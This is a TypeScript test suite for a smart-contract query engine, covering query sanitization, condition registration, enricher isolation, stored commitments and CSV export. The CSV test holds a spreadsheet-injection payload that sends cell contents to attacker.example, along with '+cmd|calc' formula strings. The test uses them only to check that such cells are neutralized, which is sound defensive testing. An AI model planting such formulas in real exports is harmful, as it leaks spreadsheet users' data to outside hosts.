import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import path from 'node:path';
import { REPO, bootTest, prepareEnv, runCliChild, seedContract } from './helpers.ts';

// Query fields, condition declarations, enricher isolation, the CSV export and stored commitments.
// The conditions come from the fixture feature test/fixtures/conditions/zzcond (CLI child processes load it too).
const env = prepareEnv({ featuresDir: path.join(REPO, 'test', 'fixtures', 'conditions'), features: '' });
after(env.cleanup);
const { d } = await bootTest(env);

const reg = await import('../src/core/registry.ts');
const engine = await import('../src/query/engine.ts');
const { sanitizeQuery } = await import('../src/server/routes-core.ts');
const { canonicalJson } = await import('../src/util/json.ts');

const P = (n: number) => `0x${String(n).padStart(40, '0')}`;
seedContract(d, { chain: 1, address: P(1), name: 'Metapool', sources: 'S1', code: 'H1' });
seedContract(d, { chain: 1, address: P(2), name: 'Metapool', sources: 'S2', code: 'H2' });
seedContract(d, { chain: 1, address: P(3), name: 'Vault', sources: 'S3', code: 'H3' });
d.prepare("INSERT INTO features(chain_id, address, feature) SELECT 1, address, 'test:f' FROM contracts").run();

test('a condition without sanitize() works through the HTTP sanitizer and CLI --where, not only through runQuery', async () => {
  const q = sanitizeQuery({ features: ['test:f'], zzExcludeName: 'Metapool', value: false });
  assert.equal((q as Record<string, unknown>).zzExcludeName, 'Metapool');
  const res = await engine.runQuery(q);
  assert.deepEqual(
    res.results.map((r) => r.address),
    [P(3)],
  );
  assert.equal(JSON.parse(engine.readCommitment(res.commitment!.id)!.canonical).query.zzExcludeName, 'Metapool', 'the applied field is committed');

  const r = runCliChild(['query', '--feature', 'test:f', '--where', '{"zzExcludeName":"Metapool"}', '--no-value', '--json']);
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(
    JSON.parse(r.stdout).results.map((x: { address: string }) => x.address),
    [P(3)],
  );
});

test('unknown fields are refused everywhere (HTTP 400, runQuery 400, CLI), so a commitment never names a condition that was not applied', async () => {
  assert.throws(() => sanitizeQuery({ features: ['test:f'], zzProbee: 1 }), (e: Error & { status?: number }) => e.status === 400 && /Unknown query field "zzProbee"/.test(e.message));
  assert.doesNotThrow(() => sanitizeQuery({ features: ['test:f'], allowPartial: true }), 'request options are not query fields');
  assert.equal('allowPartial' in sanitizeQuery({ features: ['test:f'], allowPartial: true }), false, 'and never enter the Query');
  const before = (d.prepare('SELECT COUNT(*) n FROM commitments').get() as { n: number }).n;
  await assert.rejects(engine.runQuery({ features: ['test:f'], bytecodeSelectors: ['0xa9059cbb'] } as never), (e: Error & { status?: number }) => {
    assert.equal(e.status, 400);
    assert.match(e.message, /unknown query field "bytecodeSelectors"/);
    return true;
  });
  assert.equal((d.prepare('SELECT COUNT(*) n FROM commitments').get() as { n: number }).n, before, 'nothing committed');
  const where = runCliChild(['query', '--feature', 'test:f', '--where', '{"zzProbee":"x"}', '--no-value']);
  assert.equal(where.status, 1);
  assert.match(where.stderr, /--where: unknown field zzProbee/);
  const core = runCliChild(['query', '--feature', 'test:f', '--where', '{"compiler":"0.3.0"}', '--no-value']);
  assert.match(core.stderr, /use the options for compiler/);
});

test('a sanitize() that returns an undeclared field is a loud 500, not a silently dropped condition', () => {
  assert.throws(() => engine.conditionFields({ zzBuggy: 'x' }), (e: Error & { status?: number }) => e.status === 500 && /zzBuggy: sanitize\(\) returned "zzSurprise"/.test(e.message));
  assert.deepEqual(engine.conditionFields({ zzOwner: '0xabc', zzOwnerChain: 8453 }), { zzOwner: '0xabc', zzOwnerChain: 8453 });
});

test('condition fields are declared once, never core fields, and documented', () => {
  assert.throws(() => reg.registerCondition({ key: 'zzOther', label: 'x', fields: ['zzOwnerChain'], active: () => false, filter: (r) => r }), /field "zzOwnerChain" is already declared by condition "zzOwner"/);
  assert.throws(() => reg.registerCondition({ key: 'zzCore', label: 'x', fields: ['limit'], active: () => false, filter: (r) => r }), /field "limit" is a core query field/);
  assert.throws(() => reg.registerCondition({ key: 'allowPartial', label: 'x', active: () => false, filter: (r) => r }), /core query field/);
  assert.throws(() => reg.registerCondition({ key: 'zzBad', label: 'x', fields: ['not ok'], active: () => false, filter: (r) => r }), /must be an identifier/);
  assert.deepEqual(reg.declaredFields(reg.conditions().find((c) => c.key === 'zzOwner')!), {
    zzOwner: { type: 'string', description: 'owner address' },
    zzOwnerChain: { type: 'integer', description: 'chain of the owner' },
  });
  assert.deepEqual(reg.declaredFields(reg.conditions().find((c) => c.key === 'zzExcludeName')!), { zzExcludeName: {} });
});

test('limit and minUsd: whole numbers 1-5000 over HTTP; anything else is a 400, never a bypass of the cap', () => {
  for (const limit of [-1, -12_830, 0.5, 0, 1e9, 'lots', 5001]) assert.throws(() => sanitizeQuery({ features: ['test:f'], limit }), /limit must be a whole number from 1 to 5000/, String(limit));
  assert.equal(sanitizeQuery({ features: ['test:f'], limit: '25' }).limit, 25);
  assert.equal(sanitizeQuery({ features: ['test:f'] }).limit, 500);
  assert.throws(() => sanitizeQuery({ features: ['test:f'], minUsd: -5 }), /minUsd/);
  assert.match(engine.validateQuery({ features: ['test:f'], limit: -1 }).join(), /limit: must be a whole number/);
  assert.match(engine.validateQuery({ features: ['test:f'], limit: Number.NaN }).join(), /limit/);
});

test('a block for a chain the query does not search is an error, not silently ignored', async () => {
  assert.match(engine.validateQuery({ features: ['test:f'], blocks: { '8453': 20_000_000 } }).join(), /blocks: Base \(8453\) is not one of the query's chains \(1\)/);
  const r = runCliChild(['value', '--chain', '1', '--block', 'base:20000000', P(1)]);
  assert.equal(r.status, 1);
  assert.match(r.stderr, /--block names Base, but value works on Ethereum/);
});

test('the CLI takes --same-code-chain (the example may live on a chain the query does not search)', async () => {
  seedContract(d, { chain: 8453, address: P(9), name: 'BaseTwin', sources: 'S1', code: 'H9' });
  const r = runCliChild(['query', '--chain', 'base', '--same-code-as', P(1), '--same-code-chain', '1', '--no-value', '--json']);
  assert.equal(r.status, 0, r.stderr);
  const res = JSON.parse(r.stdout);
  assert.equal(res.query.sameCodeChain, 1);
  assert.deepEqual(
    res.results.map((r: { chainId: number; address: string }) => [r.chainId, r.address]),
    [[8453, P(9)]],
  );
});

test("the CLI table names a row's compiler once: the compiler condition's evidence is not repeated, the next line says why", () => {
  const tableRows = (stdout: string) => stdout.split('\n').filter((l) => /^\s+\d+\s+0x[0-9a-f]{40}\s/.test(l));
  const both = runCliChild(['query', '--compiler', '0.2.15 || 0.3.0', '--feature', 'test:f', '--no-value']);
  assert.equal(both.status, 0, both.stderr);
  const rows = tableRows(both.stdout);
  assert.equal(rows.length, 3, both.stdout);
  for (const l of rows) {
    assert.equal(l.split('vyper 0.3.0').length - 1, 1, `the version appears once: ${l}`);
    assert.match(l, / (Metapool|Vault) · vyper 0\.3\.0 · test:f$/);
  }
  assert.match(both.stdout, /^3 deployments \(3 source matches\), not valued \(--no-value\)/m, 'never "$0 at risk" for a run that skipped valuation');
  assert.doesNotMatch(both.stdout, /\$0/);
  for (const l of rows) assert.match(l, /^\s+\d+\s+0x[0-9a-f]{40}\s+- {2}direct/, `a dash, not $0: ${l}`);
  const one = runCliChild(['query', '--same-code-as', P(1), '--no-value']);
  assert.equal(one.status, 0, one.stderr);
  assert.match(one.stdout, /^1 deployment \(1 source match\), not valued/m, 'one of each reads in the singular');
  assert.match(tableRows(one.stdout)[0], / Metapool · vyper 0\.3\.0 · the example contract$/);
  // With nothing but the compiler condition, the row ends with its version (the range is the query's own).
  const only = tableRows(runCliChild(['query', '--compiler', '0.3.0', '--no-value']).stdout);
  assert.ok(only.length >= 3);
  for (const l of only) assert.match(l, / · vyper 0\.3\.0$/);
  // The JSON keeps the full evidence for scripts.
  const json = JSON.parse(runCliChild(['query', '--compiler', '0.2.15 || 0.3.0', '--feature', 'test:f', '--no-value', '--json']).stdout);
  assert.deepEqual(json.results[0].evidence, [engine.compilerEvidence('vyper', '0.3.0', '0.2.15 || 0.3.0'), 'test:f']);
  assert.equal(json.results[0].evidence[0], 'vyper 0.3.0 within "0.2.15 || 0.3.0"');
});

test('enrichers get frozen copies: they cannot change a committed field, and the stored result still matches its commitment', async () => {
  reg.registerResultEnricher({
    id: 'zz-mutate',
    enrich: async (rows) => {
      rows[0].extras['zz-mutate'] = { big: 10n, note: 'kept' };
      (rows[0].extras as Record<string, unknown>).other = 'dropped';
      rows[0].totalUsd += 1_000_000; // throws: the row is frozen
    },
  });
  try {
    const res = await engine.runQuery({ features: ['test:f'], value: false, label: 'zz-probe-mutate' });
    assert.ok(res.warnings.some((w) => /Enricher zz-mutate failed: Cannot assign to read only property 'totalUsd'/.test(w)));
    assert.deepEqual(res.results[0].extras, { 'zz-mutate': { big: '10', note: 'kept' } }, 'its own key, made JSON-safe; the stray key dropped');
    assert.equal(res.results[0].totalUsd, 0);
    // The docs' re-check: the stored string hashes to the hash, and is exactly this stored result's list.
    const { canonical, result } = engine.readCommitment(res.commitment!.id)!;
    assert.equal(crypto.createHash('sha256').update(canonical).digest('hex'), result.commitment!.listHash);
    assert.equal(
      canonicalJson({
        version: 3,
        query: result.query,
        chains: result.chains,
        blocks: result.blocks,
        generatedAt: result.generatedAt,
        list: result.results.map((r) => [r.chainId, r.address, Math.round(r.totalUsd)]),
        partial: result.partial,
      }),
      canonical,
    );
  } finally {
    reg.removeOwned('core'); // (no-op) the enricher stays; later tests do not mind
  }
});

test('CSV: formula cells are neutralized, extras become trailing columns, positions are kept', async () => {
  const evil = '=IMAGE("https://attacker.example/c?l="&ENCODEURL(TEXTJOIN(",",1,C2:C999)))';
  d.prepare('UPDATE contracts SET security_contact = ?, name = ? WHERE address = ?').run(evil, '+cmd|calc', P(3));
  reg.registerResultEnricher({ id: 'zz-contacts', enrich: async (rows) => rows.forEach((r) => (r.extras['zz-contacts'] = { email: '@sum(1)', n: -3 })) });
  const res = await engine.runQuery({ sameCodeAs: P(3), value: false });
  const lines = engine.toCsv(res).split('\n');
  const head = lines[0].split(',');
  assert.deepEqual(head.slice(0, 3), ['rank', 'address', 'name']);
  assert.deepEqual(head.slice(14), ['chain', 'extra_zz-contacts_email', 'extra_zz-contacts_n', 'extra_zz-mutate_big', 'extra_zz-mutate_note']);
  const row = lines[1];
  assert.ok(row.includes(`'=IMAGE(""https://attacker.example`), 'the contact is text, not a formula');
  assert.ok(row.startsWith(`1,${P(3)},'+cmd|calc,`), 'so is the name');
  assert.ok(row.includes(",'@sum(1),-3,"), 'enricher text neutralized; numbers stay numbers');
  assert.equal(engine.csvCell('\t=1'), "'\t=1");
  assert.equal(engine.csvCell(' -2+3'), "' -2+3");
  assert.equal(engine.csvCell(-5), '-5');
  assert.equal(engine.csvCell('ok, "quoted"'), '"ok, ""quoted"""');
  assert.match(lines.at(-1)!, /^# list_hash [0-9a-f]{64} block  generated_at \S+ chains 1 blocks 1: partial no version 3$/);
});

test('stored results are compressed, and the oldest are pruned past BLAST_COMMITMENTS_MAX_MB (never one a replay links to)', async () => {
  const row = (id: string) => d.prepare('SELECT results, results_br, stored_bytes FROM commitments WHERE id = ?').get(id) as { results: string; results_br: Uint8Array | null; stored_bytes: number } | undefined;
  const first = await engine.runQuery({ features: ['test:f'], value: false, label: 'one' });
  const stored = row(first.commitment!.id)!;
  assert.equal(stored.results, '');
  assert.ok(stored.results_br && stored.stored_bytes === stored.results_br.length);
  d.prepare("INSERT OR REPLACE INTO replays(id, ran_at, report) VALUES ('zz-replay', 0, ?)").run(JSON.stringify({ commitmentId: first.commitment!.id, title: 't' }));
  const saved = process.env.BLAST_COMMITMENTS_MAX_MB;
  process.env.BLAST_COMMITMENTS_MAX_MB = String(1.5 / 1024); // 1.5 KB: about one stored result
  try {
    const ids: string[] = [];
    for (let i = 0; i < 4; i++) ids.push((await engine.runQuery({ features: ['test:f'], value: false, label: `n${i}` })).commitment!.id);
    assert.ok(row(ids[3]), 'the newest is kept');
    assert.equal(row(ids[0]), undefined, 'older ones are pruned');
    assert.ok(row(first.commitment!.id), 'a replay-linked one is kept');
  } finally {
    process.env.BLAST_COMMITMENTS_MAX_MB = saved;
    d.prepare("DELETE FROM replays WHERE id = 'zz-replay'").run();
  }
});

test('legacy (uncompressed) stored results still read', () => {
  d.prepare("INSERT INTO commitments(id, created_at, query, block, count, total_usd, list_hash, results) VALUES ('00000000000000aa', 0, '{}', 5, 0, 0, 'abc', ?)").run(
    JSON.stringify({ canonical: '{}', result: { results: [], generatedAt: 0 } }),
  );
  assert.equal(engine.readCommitment('00000000000000aa')!.canonical, '{}');
  assert.equal(engine.readCommitment('ffffffffffffffff'), null);
});

test('no REGEXP SQL function: user patterns only run in the time-boxed worker', () => {
  assert.throws(() => d.prepare("SELECT 'a' REGEXP 'a'").get(), /no such function: REGEXP/i);
});
